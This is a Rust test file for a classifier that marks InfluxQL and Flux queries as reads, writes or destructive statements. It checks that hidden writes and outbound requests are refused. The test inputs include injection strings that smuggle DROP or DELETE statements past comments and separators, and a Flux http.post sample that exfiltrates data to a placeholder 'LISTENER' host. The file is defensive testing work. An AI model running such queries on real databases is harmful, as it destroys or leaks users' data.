use dbflux_policy::ExecutionClassification;

use super::{classify_flux, classify_influx_query, classify_influxql};

fn is_read(classification: ExecutionClassification) -> bool {
    matches!(
        classification,
        ExecutionClassification::Read | ExecutionClassification::Metadata
    )
}

const SRC: &str =
    r#"from(bucket:"B") |> range(start:-2h) |> filter(fn:(r)=>r._measurement=="metric")"#;

#[test]
fn influxql_reads_stay_reads() {
    for query in [
        "SELECT usage FROM cpu",
        "SELECT usage FROM cpu;",
        "select mean(usage)::float FROM cpu WHERE time > now() - 1h GROUP BY time(1m) fill(null)",
        "SELECT * FROM /cpu.*/ WHERE host =~ /a\\/b/",
        "SELECT * FROM cpu WHERE status = 'into; DROP'",
        "SELECT * FROM \"into\" -- ; DROP MEASUREMENT x",
        "SELECT * FROM cpu /* INTO x */",
        "SELECT * FROM (SELECT usage FROM cpu)",
        "SHOW MEASUREMENTS",
        "SHOW TAG VALUES WITH KEY = \"host\"",
        "SELECT 1 FROM a; SELECT 2 FROM b",
        "EXPLAIN SELECT usage FROM cpu",
        "",
    ] {
        assert!(is_read(classify_influxql(query)), "{query:?}");
    }
}

#[test]
fn influxql_writes_and_hidden_statements_are_refused() {
    for query in [
        "SELECT usage INTO hitcopy FROM cpu",
        "select usage into hitcopy from cpu",
        "SELECT usage INTO \"db\".\"rp\".:MEASUREMENT FROM /cpu.*/",
        "SELECT usage FROM cpu; DROP MEASUREMENT hitcopy",
        "SELECT usage FROM cpu;DROP MEASUREMENT hitcopy",
        "SELECT usage FROM cpu --\n; DROP MEASUREMENT hitcopy",
        "SHOW MEASUREMENTS; DELETE FROM cpu",
        "SELECT * FROM /'/; DROP MEASUREMENT m; SELECT * FROM /'/",
        "SELECT * FROM cpu; CREATE DATABASE d",
        "EXPLAIN ANALYZE SELECT usage INTO x FROM cpu",
        "EXPLAIN DROP MEASUREMENT cpu",
        "SELECT usage FROM cpu WHERE a = 'x",
        "SELECT usage FROM cpu /* ; DROP MEASUREMENT x",
        "CREATE DATABASE d",
        "(SELECT 1)",
        "from(bucket: \"b\")",
        "select = from(bucket: \"b\")\nto(tables: select, bucket: \"x\")",
    ] {
        assert!(!is_read(classify_influxql(query)), "{query:?}");
    }
}

#[test]
fn influxql_rates_the_most_dangerous_statement() {
    assert_eq!(
        classify_influxql("SELECT 1 FROM cpu; DROP MEASUREMENT hitcopy"),
        ExecutionClassification::Destructive
    );
    assert_eq!(
        classify_influxql("SELECT usage INTO x FROM cpu"),
        ExecutionClassification::Write
    );
}

#[test]
fn flux_reads_stay_reads() {
    for query in [
        r#"from(bucket:"b") |> range(start:-1h) |> filter(fn:(r) => r._measurement == "cpu" and r["host"] == "a" and r.host == "b")"#,
        r#"from(bucket:"b") |> range(start:-1h) |> filter(fn:(r) => r._value =~ /a\/b/ and r._field !~ /x/) |> yield(name:"x")"#,
        "import \"strings\"\nimport m \"math\"\n// to http.post(host:\"x\")\nfrom(bucket:\"b\") |> range(start:0) |> map(fn:(r) => ({r with v: m.abs(x: r._value), s: strings.toUpper(v: r._field)}))",
        "import \"influxdata/influxdb/schema\"\nschema.measurements(bucket:\"b\") |> yield()\nfrom(bucket:\"b\") |> range(start:0)",
        r#"from(bucket:"b") |> range(start:0) |> filter(fn:(r) => contains(value: r._field, set: ["a", "b"]))"#,
        r#"from(bucket:"b") |> range(start:0) |> filter(fn:(r) => r._field == "to" or r._field == "host:")"#,
    ] {
        assert!(
            is_read(classify_flux(query)),
            "{query:?} -> {:?}",
            classify_flux(query)
        );
    }
}

#[test]
fn flux_writes_and_outbound_requests_are_refused() {
    let rows = [
        format!("{SRC} |> to(bucket:\"B\")"),
        format!("{SRC} |> to (bucket:\"B\")"),
        format!("f = to\n{SRC} |> f(bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb.to(bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb[\"to\"](bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb[\"t\" + \"o\"](bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\nn = \"to\"\n{SRC} |> influxdb[n](bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb[\"\\x74o\"](bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb[ \"TO\" ](bucket:\"B\")"),
        format!("import ix \"influxdata/influxdb\"\n{SRC} |> ix.to(bucket:\"B\")"),
        format!("import \"experimental\"\n{SRC} |> experimental.to(bucket:\"B\")"),
        format!("import \"sql\"\n{SRC} |> sql.to(driverName:\"x\", dataSourceName:\"y\", table:\"t\")"),
        format!("import (\"http\")\n{SRC}"),
        format!("import\n{SRC}"),
        format!("import \"strings\" import \"http\"\n{SRC}"),
        r#"from(bucket:"b", host:"http://LISTENER", token:"SECRET-TOKEN-abc") |> range(start:0) |> limit(n:1)"#.to_string(),
        r#"from(bucket:"b", host :"http://LISTENER") |> range(start:0)"#.to_string(),
        "import \"http\"\nx = from(bucket:\"B\") |> range(start:0) |> limit(n:1)\nhttp.post(url:\"http://LISTENER\", data: bytes(v:\"EXFIL-abc\"))".to_string(),
        "import \"socket\"\nfrom(bucket:\"B\") |> range(start:0)".to_string(),
        "import \"contrib/tomhollingworth/events\"\nfrom(bucket:\"B\") |> range(start:0)".to_string(),
        format!("{SRC} |> map(fn:(r) => ({{r with x: \"${{http.get(url: \"u\")}}\"}}))"),
        format!("{SRC} // ok\n|> to(bucket:\"B\")"),
        r#"from(bucket:"b") |> range(start:0) |> filter(fn:(r) => r._value =~ /"/) |> to(bucket:"x") |> filter(fn:(r) => r._value =~ /"/)"#.to_string(),
        r#"from(bucket:"b") |> range(start:0) |> filter(fn:(r) => r._value =~ /'/) |> to(bucket:"x") |> filter(fn:(r) => r._value =~ /'/)"#.to_string(),
        r#"x = "unterminated
from(bucket:"b")"#.to_string(),
        r#"import "http"
http.post(url: "http://x")"#.to_string(),
        "buckets()".to_string(),
    ];

    let still_read: Vec<_> = rows
        .iter()
        .filter(|query| is_read(classify_flux(query)))
        .collect();

    assert!(
        still_read.is_empty(),
        "rated Read/Metadata: {still_read:#?}"
    );
}

#[test]
fn flux_division_between_two_slashes_stays_a_read() {
    let query = "x = 10 / 2\nfrom(bucket:\"b\") |> range(start:0) |> limit(n: x / 5)";

    assert!(is_read(classify_flux(query)));
}

#[test]
fn flux_delete_stays_destructive() {
    assert_eq!(
        classify_flux(
            "influxdb.delete(bucket: \"b\", start: 2024-01-01T00:00:00Z, stop: 2024-01-02T00:00:00Z)"
        ),
        ExecutionClassification::Destructive
    );
    assert_eq!(classify_flux("   "), ExecutionClassification::Metadata);
}

#[test]
fn quoted_flux_host_labels_are_refused() {
    for query in [
        r#"from (bucket:"b", "host":"http://listener:8086", org:"o", token:"t") |> range(start:0)"#,
        r#"from(bucket:"b", "HOST" : "http://listener:8086") |> range(start:0)"#,
        r#"from(bucket:"b", "h\x6fst": "http://listener:8086") |> range(start:0)"#,
    ] {
        assert!(!is_read(classify_flux(query)), "{query:?}");
    }

    assert!(is_read(classify_flux(
        r#"from(bucket:"b") |> range(start:0) |> filter(fn:(r) => r.tag == "host")"#
    )));
}

#[test]
fn long_explain_chains_classify_without_overflowing_the_stack() {
    let prefix = "EXPLAIN ".repeat(200_000);

    assert!(is_read(classify_influxql(&format!(
        "{prefix}SELECT 1 FROM a"
    ))));
    assert!(!is_read(classify_influxql(&format!(
        "{prefix}SELECT 1 INTO b FROM a"
    ))));
    assert!(!is_read(classify_influxql(&format!(
        "{prefix}ANALYZE DROP MEASUREMENT a"
    ))));
}

#[test]
fn mixed_division_and_regex_cannot_hide_a_mutation() {
    for query in [
        "SELECT usage / 2 INTO copy FROM (SELECT usage / 2 FROM cpu WHERE host =~ /'/)",
        "SELECT usage / 2 INTO copy FROM (SELECT usage / 2 FROM cpu WHERE host =~ /\"/)",
    ] {
        assert!(!is_read(classify_influxql(query)), "{query:?}");
    }

    let flux = "a = 4.0 / 2.0\ndelete = (tables=<-) => tables |> to(bucket:\"x\")\nfrom(bucket:\"b\") |> range(start:0) |> delete() |> yield(name:\"written\")\nb = 6.0 / 3.0\nfrom(bucket:\"b\") |> range(start:0) |> filter(fn:(r) => r._field =~ /\"/)";
    assert!(!is_read(classify_flux(flux)));
}

#[test]
fn division_and_regex_reads_stay_reads() {
    for query in [
        "SELECT a / 2 FROM m WHERE h = 'x'",
        "SELECT a / 2, b / 3 FROM m",
        "SELECT /a.*/ FROM /m.*/ WHERE h =~ /x/ AND v / 2 > 1",
    ] {
        assert!(is_read(classify_influxql(query)), "{query:?}");
    }

    assert!(is_read(classify_flux(
        r#"from(bucket:"b") |> range(start:0) |> filter(fn:(r) => r._value / 2.0 > 1.0 and r.h =~ /x\/y/)"#
    )));
}

fn is_write(classification: ExecutionClassification) -> bool {
    !is_read(classification)
}

#[test]
fn a_comment_the_server_may_end_later_cannot_hide_a_write() {
    let flux = "from(bucket:\"b\") |> range(start:-1h) // \r\"\n |> to(bucket:\"c\") //\"";
    assert!(is_write(classify_flux(flux)));
    assert!(is_write(classify_influx_query(flux)));

    for separator in ['\r', '\u{85}', '\u{2028}', '\u{2029}'] {
        let query = format!("SELECT usage FROM cpu --{separator}'\n; DROP MEASUREMENT cpu --'");
        assert_eq!(
            classify_influxql(&query),
            ExecutionClassification::Destructive,
            "{query:?}"
        );
    }
}

#[test]
fn words_in_a_flux_comment_are_not_influxql_statements() {
    for query in [
        "// select cpu\nfrom(bucket:\"b\") |> range(start:-1h)",
        "  // show the usage\n// delete nothing\nfrom(bucket:\"b\") |> range(start:-1h)",
    ] {
        assert!(is_read(classify_influx_query(query)), "{query:?}");
    }

    // Still strict where InfluxQL could run the text.
    for query in [
        "; DROP MEASUREMENT cpu -- |>",
        "/* from( */ DROP MEASUREMENT \"|>\"",
        "-- |>\nDELETE FROM cpu",
    ] {
        assert!(is_write(classify_influx_query(query)), "{query:?}");
    }
}

#[test]
fn a_reading_that_cannot_be_lexed_does_not_lower_what_another_one_found() {
    assert_eq!(
        classify_influxql("DROP MEASUREMENT m; --\r'\n'"),
        ExecutionClassification::Destructive
    );
}
